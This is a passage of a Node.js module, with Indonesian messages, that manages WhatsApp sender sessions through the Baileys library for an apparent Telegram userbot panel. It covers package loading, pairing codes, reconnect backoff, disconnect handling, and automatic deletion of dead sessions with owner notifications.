  if (typeof useMultiFileAuthState !== 'function') return null

  return {
    makeWASocket,
    useMultiFileAuthState,
    fetchLatestBaileysVersion,
    DisconnectReason,
    Browsers,
    proto,
    generateWAMessageFromContent
  }
}

const BAILEYS_PACKAGE_CANDIDATES = [
  String(process.env.WA_BAILEYS_PACKAGE || '').trim(),
  '@whiskeysockets/baileys',
  'baileys'
].filter((v, idx, arr) => Boolean(v) && arr.indexOf(v) === idx)

function resolveBaileysEntryCandidates(pkgName = '@whiskeysockets/baileys') {
  const pkgDir = path.resolve(process.cwd(), 'node_modules', ...String(pkgName).split('/'))
  const pkgJsonPath = path.join(pkgDir, 'package.json')
  const candidates = []

  if (fs.existsSync(pkgJsonPath)) {
    try {
      const pkg = JSON.parse(fs.readFileSync(pkgJsonPath, 'utf8'))
      const rawEntries = []
      if (typeof pkg.main === 'string') rawEntries.push(pkg.main)
      if (typeof pkg.module === 'string') rawEntries.push(pkg.module)
      const exp = pkg.exports
      if (typeof exp === 'string') {
        rawEntries.push(exp)
      } else if (exp && typeof exp === 'object') {
        const dot = exp['.'] ?? exp
        if (typeof dot === 'string') {
          rawEntries.push(dot)
        } else if (dot && typeof dot === 'object') {
          for (const key of ['import', 'node', 'default', 'require']) {
            const val = dot[key]
            if (typeof val === 'string') rawEntries.push(val)
            else if (val && typeof val === 'object' && typeof val.default === 'string') {
              rawEntries.push(val.default)
            }
          }
        }
      }
      for (const rel of rawEntries) {
        const full = path.resolve(pkgDir, rel)
        if (fs.existsSync(full) && !candidates.includes(full)) candidates.push(full)
      }
    } catch {}
  }

  for (const fallbackRel of ['lib/index.js', 'dist/index.js', 'src/index.js', 'index.js', 'lib/index.mjs', 'dist/index.mjs']) {
    const full = path.resolve(pkgDir, fallbackRel)
    if (fs.existsSync(full) && !candidates.includes(full)) candidates.push(full)
  }

  return { pkgDir, pkgJsonPath, candidates }
}

async function loadBaileys() {
  const rt = runtime()
  if (rt.baileys) return rt.baileys

  const rootPkg = path.resolve(process.cwd(), 'package.json')
  const rootReq = createRequire(fs.existsSync(rootPkg) ? rootPkg : import.meta.url)
  const localReq = createRequire(import.meta.url)
  const errors = []

  const tryLoad = async (label, loader) => {
    try {
      const mod = await loader()
      const parsed = extractBaileysExports(mod)
      if (parsed) return parsed
      const keys = mod && typeof mod === 'object' ? Object.keys(mod).slice(0, 8).join(',') : typeof mod
      errors.push(`${label}: export tidak cocok (${keys || 'kosong'})`)
      return null
    } catch (e) {
      errors.push(`${label}: ${String(e?.code || '')} ${String(e?.message || e)}`.trim())
      return null
    }
  }

  let loaded = null

  for (const pkgName of BAILEYS_PACKAGE_CANDIDATES) {
    loaded = await tryLoad(`import(${pkgName})`, () => import(pkgName))
    if (loaded) break

    loaded = await tryLoad(`rootReq(${pkgName})`, () => rootReq(pkgName))
    if (loaded) break

    loaded = await tryLoad(`localReq(${pkgName})`, () => localReq(pkgName))
    if (loaded) break

    const { pkgDir, pkgJsonPath, candidates } = resolveBaileysEntryCandidates(pkgName)
    if (fs.existsSync(pkgDir) && fs.existsSync(pkgJsonPath)) {
      for (const filePath of candidates) {
        loaded = await tryLoad(`file-import(${pkgName}/${path.basename(filePath)})`, () => import(pathToFileURL(filePath).href))
        if (loaded) break
        loaded = await tryLoad(`file-req(${pkgName}/${path.basename(filePath)})`, () => rootReq(filePath))
        if (loaded) break
      }
      if (loaded) break
    }
  }

  if (loaded) {
    rt.baileys = loaded
    return rt.baileys
  }

  const detail = errors.slice(0, 2).join(' | ').slice(0, 240)
  console.error(`[WA BAILEYS LOAD FAIL] ${errors.join(' || ')}`)

  const err = new Error(
    `BAILEYS_BELUM_TERINSTALL (${detail || 'gagal memuat @whiskeysockets/baileys'}). Pastikan package.json & start.sh terbaru lalu restart panel.`
  )
  err.code = 'BAILEYS_LOAD_ERROR'
  throw err
}

function generateWAMessageFromContent(jid, content, options = {}) {
  const baileys = runtime().baileys
  if (typeof baileys?.generateWAMessageFromContent === 'function') {
    return baileys.generateWAMessageFromContent(jid, content, options)
  }
  const proto = baileys?.proto
  const msgId = `3EB0${randomUUID().replace(/-/g, '').slice(0, 16).toUpperCase()}`
  const msgObj = proto?.Message ? proto.Message.fromObject(content) : content
  return {
    key: {
      remoteJid: jid,
      fromMe: true,
      id: msgId
    },
    message: msgObj
  }
}

async function fetchBaileysVersionSafe(fetchLatestBaileysVersion) {
  if (typeof fetchLatestBaileysVersion !== 'function') {
    return { version: undefined }
  }
  let timer = null
  try {
    return await Promise.race([
      fetchLatestBaileysVersion(),
      new Promise((resolve) => {
        timer = setTimeout(() => resolve({ version: undefined }), BAILEYS_VERSION_TIMEOUT_MS)
        timer.unref?.()
      })
    ])
  } catch {
    return { version: undefined }
  } finally {
    if (timer) clearTimeout(timer)
  }
}

const silentLogger = {
  level: 'silent',
  trace() {},
  debug() {},
  info() {},
  warn() {},
  error() {},
  fatal() {},
  child() { return this }
}

function createBoundedCache({ maxKeys = 500, ttlMs = 120_000 } = {}) {
  const store = new Map()

  const prune = (now) => {
    for (const [k, entry] of store) {
      if (entry.expiresAt <= now) {
        store.delete(k)
      } else {
        break
      }
    }
    while (store.size > maxKeys) {
      const oldestKey = store.keys().next().value
      if (oldestKey === undefined) break
      store.delete(oldestKey)
    }
  }

  return {
    get(key) {
      const entry = store.get(key)
      if (!entry) return undefined
      if (entry.expiresAt <= Date.now()) {
        store.delete(key)
        return undefined
      }
      return entry.value
    },
    set(key, value) {
      const now = Date.now()
      store.delete(key)
      store.set(key, { value, expiresAt: now + ttlMs })
      if (store.size > maxKeys) {
        prune(now)
      }
    },
    del(key) {
      store.delete(key)
    },
    flushAll() {
      store.clear()
    }
  }
}

function shouldIgnoreWaJid(jid = '') {
  const target = String(jid || '')
  return (
    !target ||
    target === 'status@broadcast' ||
    target.endsWith('@broadcast') ||
    target.endsWith('@newsletter')
  )
}

function clearReconnect(key) {
  const rt = runtime()
  const timer = rt.reconnectTimers.get(key)
  if (timer) clearTimeout(timer)
  rt.reconnectTimers.delete(key)
}

function clearStableTimer(key) {
  const rt = runtime()
  const timer = rt.stableTimers.get(key)
  if (timer) clearTimeout(timer)
  rt.stableTimers.delete(key)
}

function clearConnectTimeout(key) {
  const rt = runtime()
  const timer = rt.connectTimers.get(key)
  if (timer) clearTimeout(timer)
  rt.connectTimers.delete(key)
}

function clearPairingTimeout(key) {
  const rt = runtime()
  const timer = rt.pairingTimers.get(key)
  if (timer) clearTimeout(timer)
  rt.pairingTimers.delete(key)
}

async function destroySocketRow(row, {
  logout = false,
  reason = 'SENDER_CLOSED'
} = {}) {
  if (!row) return false

  const sock = row.sock
  row.closeHandled = true
  row.state = 'close'
  row.notifyConnected = null
  row.notifyCtx = null

  try { row.msgRetryCache?.flushAll?.() } catch {}
  try { row.userDevicesCache?.flushAll?.() } catch {}
  try { row.groupMetadataCache?.flushAll?.() } catch {}
  row.msgRetryCache = null
  row.userDevicesCache = null
  row.groupMetadataCache = null

  if (!sock) return false

  try { sock.ev?.removeAllListeners?.() } catch {}
  try { sock.ws?.removeAllListeners?.() } catch {}

  if (logout) {
    try { await sock.logout?.() } catch {}
  }

  try { sock.ws?.close?.() } catch {}
  try { sock.end?.(new Error(reason)) } catch {}

  if (row.sock === sock) row.sock = null
  return true
}

async function closeSocket(key, {
  logout = false,
  expectedRow = null,
  expectedSock = null,
  reason = 'SENDER_CLOSED'
} = {}) {
  const rt = runtime()
  const row = rt.sockets.get(key)

  if (!row) {
    clearReconnect(key)
    clearStableTimer(key)
    clearConnectTimeout(key)
    clearPairingTimeout(key)
    return false
  }

  if (expectedRow && row !== expectedRow) return false
  if (expectedSock && row.sock !== expectedSock) return false

  clearReconnect(key)
  clearStableTimer(key)
  clearConnectTimeout(key)
  clearPairingTimeout(key)

  if (rt.sockets.get(key) === row) {
    rt.sockets.delete(key)
  }

  return destroySocketRow(row, { logout, reason })
}

async function notifyOwnerRich(ownerId, html, notifyCtx = null) {
  const id = Number(ownerId || 0)
  if (!id) return false

  if (notifyCtx?.rich?.reply) {
    try {
      await sendRichSafe(notifyCtx, html, {
        title: 'WhatsApp Sender Auto Delete',
        description: 'Session sender otomatis dihapus.',
        forcePremium: true
      })
      return true
    } catch {}
  }

  const ui = getControlUI()
  if (ui?.sendRich) {
    try {
      await ui.sendRich(id, html, { modeOwnerId: id })
      return true
    } catch (error) {
      console.warn(`[WA NOTIFY CONTROL UI] owner=${id}: ${error?.message || error}`)
    }
  }

  const rt = runtime()
  const ubotRuntime = rt.manager?.get?.(id)
  if (ubotRuntime?.client) {
    try {
      const plain = String(html)
        .replace(/<tg-emoji[^>]*>/gi, '')
        .replace(/<\/tg-emoji>/gi, '')
        .replace(/<[^>]+>/g, '')
        .trim()
      await ubotRuntime.client.sendText('me', plain)
      return true
    } catch {}
  }

  return false
}

async function autoDeleteDeadSender(ownerId, phone, {
  isPermanent = false,
  code = 0,
  errorText = '',
  attempts = MAX_RECONNECT_ATTEMPTS,
  notifyCtx = null,
  sendNotification = true
} = {}) {
  const rt = runtime()
  const key = deviceKey(ownerId, phone)

  if (rt.autoDeleting.has(key)) return false
  rt.autoDeleting.add(key)

  try {
    clearReconnect(key)
    clearStableTimer(key)
    clearConnectTimeout(key)
    clearPairingTimeout(key)
    rt.reconnectAttempts.delete(key)
    rt.conflictAttempts.delete(key)

    const currentRow = rt.sockets.get(key)
    const savedNotifyCtx = rt.reconnectNotifyCtx.get(key) || null
    rt.reconnectNotifyCtx.delete(key)
    const ctxToNotify = notifyCtx || currentRow?.notifyCtx || savedNotifyCtx || null

    if (currentRow) {
      currentRow.manualDelete = true
      rt.sockets.delete(key)
      await destroySocketRow(currentRow, {
        logout: false,
        reason: isPermanent ? 'SENDER_PERMANENT_CLOSED' : 'SENDER_RECONNECT_EXHAUSTED'
      }).catch(() => {})
    }

    removeSenderSessionDir(ownerId, phone)
    removeDevice(ownerId, phone)

    const reasonLabel = isPermanent
      ? `Diputus Permanen Dari WhatsApp (Code ${code || 401})`
      : `Gagal Reconnect ${attempts}/${MAX_RECONNECT_ATTEMPTS}x Berturut-turut`
    const detailText = String(
      errorText || (
        isPermanent
          ? 'Session logged out / revoked dari perangkat WhatsApp.'
          : `Tidak dapat terhubung kembali setelah ${MAX_RECONNECT_ATTEMPTS}x percobaan reconnect.`
      )
    ).slice(0, 180)

    console.warn(
      `[WA SENDER AUTO DELETE] owner=${ownerId} phone=${phone} ` +
      `reason="${reasonLabel}" detail="${detailText}"`
    )

    if (sendNotification) {
      const html = `
<h1>${pe(ctxToNotify, 'alert')} SENDER AUTO DELETE</h1>
<p>${pe(ctxToNotify, 'boom')} Session WhatsApp sender otomatis dihapus agar tidak reconnect terus-menerus.</p>
<hr>
<table bordered striped compact>
<tr><th>${pe(ctxToNotify, 'sender')} Nomor Sender</th><td><code>${esc(maskPhone(phone))}</code></td></tr>
<tr><th>${pe(ctxToNotify, 'status')} Status</th><td><b>✕ SESSION DIHAPUS OTOMATIS</b></td></tr>
<tr><th>${pe(ctxToNotify, 'retry')} Percobaan</th><td><b>${isPermanent ? 'LANGSUNG HAPUS (PERMANEN)' : `${attempts} / ${MAX_RECONNECT_ATTEMPTS}x RECONNECT GAGAL`}</b></td></tr>
<tr><th>${pe(ctxToNotify, 'info')} Penyebab</th><td><b>${esc(reasonLabel)}</b></td></tr>
<tr><th>${pe(ctxToNotify, 'pair')} Solusi</th><td>Ketik <code>.addsender ${esc(phone)}</code> untuk pairing ulang</td></tr>
</table>
<details open>
<summary>${pe(ctxToNotify, 'thought')} DETAIL KONEKSI</summary>
<p>${esc(detailText)}</p>
</details>
${richFooter(ctxToNotify)}`.trim()

      await notifyOwnerRich(ownerId, html, ctxToNotify).catch(() => {})
    }

    return true
  } finally {
    rt.autoDeleting.delete(key)
  }
}

function schedulePairingTimeout(ownerId, phone, runtimeRow) {
  const rt = runtime()
  const key = deviceKey(ownerId, phone)

  clearPairingTimeout(key)

  const timer = setTimeout(() => {
    rt.pairingTimers.delete(key)

    const current = rt.sockets.get(key)
    if (current !== runtimeRow || runtimeRow?.state === 'open') return

    autoDeleteDeadSender(ownerId, phone, {
      isPermanent: true,
      code: 408,
      errorText: 'Waktu tunggu pairing habis (Pairing Timeout).',
      notifyCtx: runtimeRow?.notifyCtx || null,
      sendNotification: true
    }).catch(() => {})

    console.warn(
      `[WA SENDER PAIRING TIMEOUT] owner=${ownerId} phone=${phone} • session & socket dibersihkan`
    )
  }, PAIRING_TIMEOUT_MS)

  timer.unref?.()
  rt.pairingTimers.set(key, timer)
  return timer
}

function scheduleConnectTimeout(ownerId, phone, runtimeRow) {
  const rt = runtime()
  const key = deviceKey(ownerId, phone)

  clearConnectTimeout(key)

  const timer = setTimeout(async () => {
    rt.connectTimers.delete(key)

    const current = rt.sockets.get(key)
    if (current !== runtimeRow || runtimeRow?.state === 'open' || runtimeRow?.manualDelete) {
      return
    }

    const { notifyCtx, notifyConnected } = runtimeRow
    await closeSocket(key, {
      expectedRow: runtimeRow,
      reason: 'CONNECT_WATCHDOG_TIMEOUT'
    }).catch(() => {})

    const fresh = findDevice(ownerId, phone)
    if (!fresh || fresh.active === false || fresh.status === 'deleting') {
      rt.reconnectAttempts.delete(key)
      rt.conflictAttempts.delete(key)
      return
    }

    const attempted = Math.max(0, Number(rt.reconnectAttempts.get(key) || 0))
    if (attempted >= MAX_RECONNECT_ATTEMPTS) {
      await autoDeleteDeadSender(ownerId, phone, {
        isPermanent: false,
        code: 408,
        errorText: `Timeout koneksi setelah ${MAX_RECONNECT_ATTEMPTS}x percobaan reconnect.`,
        attempts: attempted,
        notifyCtx,
        sendNotification: true
      }).catch(() => {})
      return
    }

    updateDevice(ownerId, phone, {
      status: 'reconnecting',
      lastError: 'CONNECT_TIMEOUT'
    })

    const queued = scheduleReconnect(
      fresh,
      'connect-timeout',
      notifyCtx,
      notifyConnected
    )

    if (!queued) {
      await autoDeleteDeadSender(ownerId, phone, {
        isPermanent: false,
        code: 408,
        errorText: `Timeout koneksi setelah ${MAX_RECONNECT_ATTEMPTS}x percobaan reconnect.`,
        attempts: MAX_RECONNECT_ATTEMPTS,
        notifyCtx,
        sendNotification: true
      }).catch(() => {})
    }
  }, CONNECT_WATCHDOG_MS)

  timer.unref?.()
  rt.connectTimers.set(key, timer)
  return timer
}

function scheduleReconnect(
  entry,
  reason = 'connection-close',
  notifyCtx = null,
  notifyConnected = null,
  { fast = false, customDelayMs = 0, countAttempt = true } = {}
) {
  const rt = runtime()
  const ownerId = Number(entry?.ownerId || 0)
  const phone = normalizePhone(entry?.phone || '')
  if (!ownerId || !phone) return false

  const key = deviceKey(ownerId, phone)

  if (rt.autoDeleting.has(key)) return false
  if (rt.reconnectTimers.has(key)) return true

  const attempted = Math.max(0, Number(rt.reconnectAttempts.get(key) || 0))
  if (countAttempt && attempted >= MAX_RECONNECT_ATTEMPTS) {
    return false
  }

  const nextAttempt = countAttempt ? attempted + 1 : Math.max(1, attempted)
  if (countAttempt) {
    rt.reconnectAttempts.set(key, nextAttempt)
  }
  const delay = customDelayMs > 0
    ? customDelayMs
    : fast
      ? 1000
      : Math.min(RECONNECT_MAX_MS, RECONNECT_BASE_MS * nextAttempt)

  console.log(
    `[WA SENDER RECONNECT] owner=${ownerId} phone=${phone} ` +
    `attempt=${nextAttempt}/${MAX_RECONNECT_ATTEMPTS} delay=${delay}ms reason=${reason}`
  )

  const timer = setTimeout(() => {
    rt.reconnectTimers.delete(key)

    const fresh = findDevice(ownerId, phone)
    if (!fresh || fresh.active === false || fresh.status === 'deleting') {
      rt.reconnectAttempts.delete(key)
      return
    }

    startDevice(fresh, {
      reason: `reconnect-${nextAttempt}-of-${MAX_RECONNECT_ATTEMPTS}`,
      notifyConnected,
      notifyCtx
    }).catch(async (error) => {
      const errText = String(error?.message || error)
      if (errText === 'WA_MODULE_RELOADED') return
      if (error?.code === 'BAILEYS_LOAD_ERROR' || errText.startsWith('BAILEYS_BELUM_TERINSTALL')) {
        rt.reconnectAttempts.delete(key)
        console.warn(`[WA SENDER RECONNECT PAUSED] owner=${ownerId} phone=${phone}: ${errText}`)
        return
      }

      console.warn(
        `[WA SENDER RECONNECT FAIL] owner=${ownerId} phone=${phone} ` +
        `attempt=${nextAttempt}/${MAX_RECONNECT_ATTEMPTS}: ${errText}`
      )

      if (nextAttempt >= MAX_RECONNECT_ATTEMPTS) {
        await autoDeleteDeadSender(ownerId, phone, {
          isPermanent: false,
          code: 0,
          errorText: errText,
          attempts: nextAttempt,
          notifyCtx,
          sendNotification: true
        }).catch(() => {})
      } else {
        scheduleReconnect(fresh, `retry-after-error-${nextAttempt}`, notifyCtx, notifyConnected)
      }
    })
  }, delay)

  timer.unref?.()
  rt.reconnectTimers.set(key, timer)
  return true
}

async function startDevice(entry, {
  reason = 'manual',
  notifyConnected = null,
  notifyCtx = null,
  forceNew = false
} = {}) {
  const rt = runtime()
  const ownerId = Number(entry?.ownerId || 0)
  const moduleInstance = rt.moduleInstance || MODULE_INSTANCE
  const phone = normalizePhone(entry?.phone || '')
  if (!ownerId || !phone) throw new Error('SENDER_DATA_INVALID')

  const key = deviceKey(ownerId, phone)
  if (rt.starts.has(key)) return rt.starts.get(key)

  const job = (async () => {
    const {
      makeWASocket,
      useMultiFileAuthState,
      fetchLatestBaileysVersion,
      DisconnectReason,
      Browsers
    } = await loadBaileys()

    ensureDirs()
    const dir = sessionDir(ownerId, phone)
    fs.mkdirSync(dir, { recursive: true })

    if (forceNew) {
      await closeSocket(key).catch(() => {})
    } else {
      const current = rt.sockets.get(key)
      if (current?.state === 'open' && current?.sock) return current
      if (current?.sock) await closeSocket(key).catch(() => {})
    }

    updateDevice(ownerId, phone, {
      active: true,
      status: 'connecting',
      lastStartReason: reason,
      lastError: ''
    })

    const { state, saveCreds } = await useMultiFileAuthState(dir)
    const versionInfo = await fetchBaileysVersionSafe(fetchLatestBaileysVersion)

    if (rt.moduleInstance && rt.moduleInstance !== moduleInstance) {
      throw new Error('WA_MODULE_RELOADED')
    }

    const msgRetryCache = createBoundedCache({ maxKeys: 300, ttlMs: 60_000 })
    const userDevicesCache = createBoundedCache({ maxKeys: 2000, ttlMs: 1_800_000 })
    const groupMetadataCache = createBoundedCache({ maxKeys: 300, ttlMs: 600_000 })

    const sock = makeWASocket({
      ...(Array.isArray(versionInfo?.version) ? { version: versionInfo.version } : {}),
      auth: state,
      logger: silentLogger,
      blockAutoJoinGroups: false,
      browser: Browsers?.ubuntu
        ? Browsers.ubuntu('Chrome')
        : ['Ubuntu', 'Chrome', '120.0.0'],
      keepAliveIntervalMs: 25_000,
      connectTimeoutMs: 60_000,
      defaultQueryTimeoutMs: 60_000,
      retryRequestDelayMs: 500,
      syncFullHistory: false,
      shouldSyncHistoryMessage: () => false,
      shouldIgnoreJid: shouldIgnoreWaJid,
      emitOwnEvents: false,
      maxMsgRetryCount: 1,
      msgRetryCounterCache: msgRetryCache,
      userDevicesCache,
      cachedGroupMetadata: async (jid) => groupMetadataCache.get(jid),
      markOnlineOnConnect: false,
      generateHighQualityLinkPreview: false
    })

    try {
      sock.ws?.on?.('error', (wsErr) => {
        console.warn(`[WA WS ERROR] owner=${ownerId} phone=${phone}: ${String(wsErr?.message || wsErr)}`)
      })
    } catch {}

    if (rt.moduleInstance && rt.moduleInstance !== moduleInstance) {
      try { sock.ev?.removeAllListeners?.() } catch {}
      try { sock.ws?.removeAllListeners?.() } catch {}
      try { sock.ws?.close?.() } catch {}
      try { sock.end?.(new Error('WA_MODULE_RELOADED')) } catch {}
      msgRetryCache.flushAll()
      userDevicesCache.flushAll()
      throw new Error('WA_MODULE_RELOADED')
    }

    const runtimeRow = {
      ownerId,
      phone,
      sock,
      msgRetryCache,
      userDevicesCache,
      groupMetadataCache,
      state: 'connecting',
      connectedAt: null,
      notifyConnected,
      notifyCtx: notifyCtx || null,
      closeHandled: false,
      manualDelete: false,
      pairingInProgress: reason === 'pairing'
    }
    rt.sockets.set(key, runtimeRow)

    let markedPaired = Boolean(state?.creds?.registered)
    sock.ev.on('creds.update', async () => {
      try {
        await saveCreds()
        if (!markedPaired && state?.creds?.registered) {
          markedPaired = true
          updateDevice(ownerId, phone, { paired: true })
        }
      } catch (error) {
        console.warn(`[WA CREDS SAVE FAIL] owner=${ownerId} phone=${phone}: ${error?.message || error}`)
      }
    })

    sock.ev.on('connection.update', async (update = {}) => {
      const connection = String(update?.connection || '')

      const mappedRow = rt.sockets.get(key)
      if (mappedRow !== runtimeRow) {
        if (connection === 'close') {
          await destroySocketRow(runtimeRow, {
            reason: 'STALE_SOCKET_CLOSED'
          }).catch(() => {})
        }
        return
      }

      if (connection === 'connecting') {
        runtimeRow.state = 'connecting'
        updateDevice(ownerId, phone, { status: 'connecting' })
        return
      }

      if (connection === 'open') {
        runtimeRow.state = 'open'
        runtimeRow.closeHandled = false
        runtimeRow.pairingInProgress = false
        runtimeRow.connectedAt = new Date().toISOString()
        clearReconnect(key)
        clearStableTimer(key)
        clearConnectTimeout(key)
        clearPairingTimeout(key)
        rt.reconnectNotifyCtx.delete(key)

        const stableTimer = setTimeout(() => {
          rt.stableTimers.delete(key)
          const active = rt.sockets.get(key)
          if (active === runtimeRow && active.state === 'open') {
            rt.reconnectAttempts.delete(key)
            rt.conflictAttempts.delete(key)
          }
        }, STABLE_CONNECTION_MS)
        stableTimer.unref?.()
        rt.stableTimers.set(key, stableTimer)

        updateDevice(ownerId, phone, {
          active: true,
          paired: true,
          status: 'open',
          connectedAt: runtimeRow.connectedAt,
          lastError: ''
        })

        console.log(`[WA SENDER] owner=${ownerId} phone=${phone} CONNECTED`)

        const notify = runtimeRow.notifyConnected
        runtimeRow.notifyConnected = null
        runtimeRow.notifyCtx = null
        if (typeof notify === 'function') {
          Promise.resolve().then(notify).catch(() => {})
        }
        return
      }

      if (connection === 'close') {
        if (runtimeRow.closeHandled) return
        const pendingNotifyConnected = runtimeRow.notifyConnected
        const pendingNotifyCtx = runtimeRow.notifyCtx
        const code = getDisconnectCode(update?.lastDisconnect)
        const errText = String(update?.lastDisconnect?.error?.message || '')
        const permanent = isPermanentWaDisconnect(code, errText, DisconnectReason)
        const replaced = isReplacedWaDisconnect(code, errText, DisconnectReason)
        const isRestartRequired = code === Number(DisconnectReason?.restartRequired || 515)

        await closeSocket(key, {
          expectedRow: runtimeRow,
          reason: permanent
            ? 'SENDER_PERMANENT_CLOSED'
            : replaced
              ? 'SENDER_CONNECTION_REPLACED'
              : 'SENDER_DISCONNECTED'
        }).catch(() => {})

        const fresh = findDevice(ownerId, phone)
        if (runtimeRow.manualDelete || !fresh || fresh.active === false || fresh.status === 'deleting') {
          rt.reconnectAttempts.delete(key)
          rt.conflictAttempts.delete(key)
          return
        }

        if (permanent) {
          await autoDeleteDeadSender(ownerId, phone, {
            isPermanent: true,
            code,
            errorText: errText,
            notifyCtx: pendingNotifyCtx,
            sendNotification: true
          }).catch(() => {})
          return
        }

        if (replaced) {
          const conflicts = Math.max(0, Number(rt.conflictAttempts.get(key) || 0)) + 1
          rt.conflictAttempts.set(key, conflicts)

          if (conflicts > MAX_CONFLICT_RETRIES) {
            updateDevice(ownerId, phone, {
              status: 'conflict',
              lastDisconnectCode: 440,
              lastError: 'Session aktif di proses/server lain (440 connectionReplaced)'
            })
            console.warn(
              `[WA SENDER CONFLICT] owner=${ownerId} phone=${phone} code=440 -> ` +
              'reconnect dihentikan agar tidak spam (pastikan session tidak dipakai dobel).'
            )
            return
          }

          updateDevice(ownerId, phone, {
            status: 'reconnecting',
            lastDisconnectCode: 440,
            lastError: errText || 'connectionReplaced'
          })

          scheduleReconnect(
            fresh,
            'close-440-once',
            pendingNotifyCtx,
            pendingNotifyConnected,
            { customDelayMs: 8_000, countAttempt: false }
          )
          return
        }

        const attempted = Math.max(0, Number(rt.reconnectAttempts.get(key) || 0))
        if (attempted >= MAX_RECONNECT_ATTEMPTS) {
          await autoDeleteDeadSender(ownerId, phone, {
            isPermanent: false,
            code,
            errorText: errText,
            attempts: attempted,
            notifyCtx: pendingNotifyCtx,
            sendNotification: true
          }).catch(() => {})
          return
        }

        updateDevice(ownerId, phone, {
          status: 'reconnecting',
          lastDisconnectCode: code || 0,
          lastError: errText
        })

        const queued = scheduleReconnect(
          fresh,
          `close-${code || 'unknown'}`,
          pendingNotifyCtx,
          pendingNotifyConnected,
          { fast: isRestartRequired }
        )

        if (!queued) {
          await autoDeleteDeadSender(ownerId, phone, {
            isPermanent: false,
            code,
            errorText: errText,
            attempts: MAX_RECONNECT_ATTEMPTS,
            notifyCtx: pendingNotifyCtx,
            sendNotification: true
          }).catch(() => {})
        }
      }
    })

    const isRegistered = Boolean(state?.creds?.registered || state?.creds?.me?.id)
    if (isRegistered) {
      updateDevice(ownerId, phone, { paired: true })
    }

    if (reason !== 'pairing' || isRegistered) {
      scheduleConnectTimeout(ownerId, phone, runtimeRow)
    }

    return {
      ...runtimeRow,
      registered: Boolean(state?.creds?.registered)
    }
  })()

  rt.starts.set(key, job)
  try {
    return await job
  } finally {
    rt.starts.delete(key)
  }
}

async function resetLoggedOutSession(ownerId, phone) {
  const key = deviceKey(ownerId, phone)
  const existingRow = runtime().sockets.get(key)
  if (existingRow) existingRow.manualDelete = true

  await closeSocket(key).catch(() => {})

  try {
    fs.rmSync(sessionDir(ownerId, phone), {
      recursive: true,
      force: true
    })
  } catch {}

  fs.mkdirSync(sessionDir(ownerId, phone), { recursive: true })

  updateDevice(ownerId, phone, {
    active: true,
    paired: false,
    status: 'reset_for_pairing',
    lastError: ''
  })
}

async function requestPairCode(ownerId, phone, notifyConnected, notifyCtx = null) {
  const runtimeRow = await startDevice({ ownerId, phone }, {
    reason: 'pairing',
    notifyConnected,
    notifyCtx,
    forceNew: true
  })

  if (runtimeRow?.registered) {
    return { alreadyPaired: true, code: '' }
  }

  await sleep(1200)

  let lastError = null
  const key = deviceKey(ownerId, phone)

  for (let attempt = 1; attempt <= PAIRING_RETRIES; attempt++) {
    try {
      const currentRow = runtime().sockets.get(key)
      if (currentRow?.manualDelete || currentRow?.state === 'close') {
        throw new Error('PAIRING_SOCKET_DITUTUP')
      }
      const pairingSock = currentRow?.sock || runtimeRow?.sock
      if (!pairingSock) throw new Error('PAIRING_SOCKET_TIDAK_TERSEDIA')

      let code = ''
      if (CUSTOM_PAIR_CODE.length === 8) {
        try {
          code = await pairingSock.requestPairingCode(phone, CUSTOM_PAIR_CODE)
        } catch {
          code = await pairingSock.requestPairingCode(phone)
        }
      } else {
        code = await pairingSock.requestPairingCode(phone)
      }

      if (code) {
        const activeRow = runtime().sockets.get(key) || runtimeRow

        updateDevice(ownerId, phone, {
          active: true,
          paired: false,
          status: 'pairing',
          pairingRequestedAt: new Date().toISOString()
        })

        schedulePairingTimeout(ownerId, phone, activeRow)

        return { alreadyPaired: false, code: String(code) }
      }
    } catch (error) {
      lastError = error
      await sleep(Math.min(3000, 700 * attempt))
    }
  }

  await autoDeleteDeadSender(ownerId, phone, {
    isPermanent: true,
    code: 0,
    errorText: String(lastError?.message || 'PAIRING_CODE_GAGAL'),
    notifyCtx,
    sendNotification: false
  }).catch(() => {})

  throw new Error(
    `PAIRING_CODE_GAGAL${lastError?.message ? `: ${lastError.message}` : ''}`
  )
}

function discoverSavedSenders(filterOwnerId = 0) {
  ensureDirs()
  const targetOwner = Number(filterOwnerId || 0)
  const store = readStore()
  const merged = new Map()

  for (const row of Object.values(store.devices)) {
    const ownerId = Number(row?.ownerId || 0)
    const phone = normalizePhone(row?.phone || '')
    if (!ownerId || !phone) continue
    if (targetOwner && ownerId !== targetOwner) continue
    if (row?.active === false || row?.status === 'deleting') continue

    const hasCreds = hasSavedCredsOnDisk(ownerId, phone)
    if (!hasCreds && !row?.paired) {
      if (['pairing', 'starting', 'reset_for_pairing'].includes(String(row?.status || ''))) {
        removeSenderSessionDir(ownerId, phone)
        removeDevice(ownerId, phone)
      }
      continue
    }

    merged.set(deviceKey(ownerId, phone), { ...row, ownerId, phone })
  }

  try {
    const ownerDirs = fs.readdirSync(SESSION_ROOT, { withFileTypes: true })
    for (const ownerDirent of ownerDirs) {
      if (!ownerDirent.isDirectory()) continue
      const ownerId = Number(ownerDirent.name)
      if (!Number.isSafeInteger(ownerId) || ownerId <= 0) continue
      if (targetOwner && ownerId !== targetOwner) continue

      const ownerPath = path.join(SESSION_ROOT, ownerDirent.name)
      let phoneDirs = []
      try {
        phoneDirs = fs.readdirSync(ownerPath, { withFileTypes: true })
      } catch {
        continue
      }

      for (const phoneDirent of phoneDirs) {
        if (!phoneDirent.isDirectory()) continue
        const phone = normalizePhone(phoneDirent.name)
        if (!phone) continue

        const key = deviceKey(ownerId, phone)
        if (merged.has(key)) continue

        const existing = store.devices[key]
        if (existing && (existing.active === false || existing.status === 'deleting')) continue
        if (!hasSavedCredsOnDisk(ownerId, phone)) continue

        const restored = updateDevice(ownerId, phone, {
          active: true,
          paired: true,
          status: 'saved'
        })
        merged.set(key, restored)
      }
    }
  } catch {}

  return [...merged.values()].sort((a, b) =>
    Number(a.ownerId) - Number(b.ownerId) || String(a.phone).localeCompare(String(b.phone))
  )
}

async function ensureSenderStarted(row, reason = 'startup-auto-reconnect') {
  const rt = runtime()
  const ownerId = Number(row?.ownerId || 0)
  const phone = normalizePhone(row?.phone || '')
  if (!ownerId || !phone) return false

  const key = deviceKey(ownerId, phone)
  if (rt.autoDeleting.has(key)) return false
  if (rt.starts.has(key) || rt.reconnectTimers.has(key)) return false

  const current = rt.sockets.get(key)
  if (current?.sock && (current.state === 'open' || current.state === 'connecting')) {
    return false
  }

  try {
    await startDevice({ ...row, ownerId, phone }, { reason })
    console.log(
      `[WA SENDER AUTO RECONNECT] owner=${ownerId} phone=${phone} STARTED (${reason})`
    )
    return true
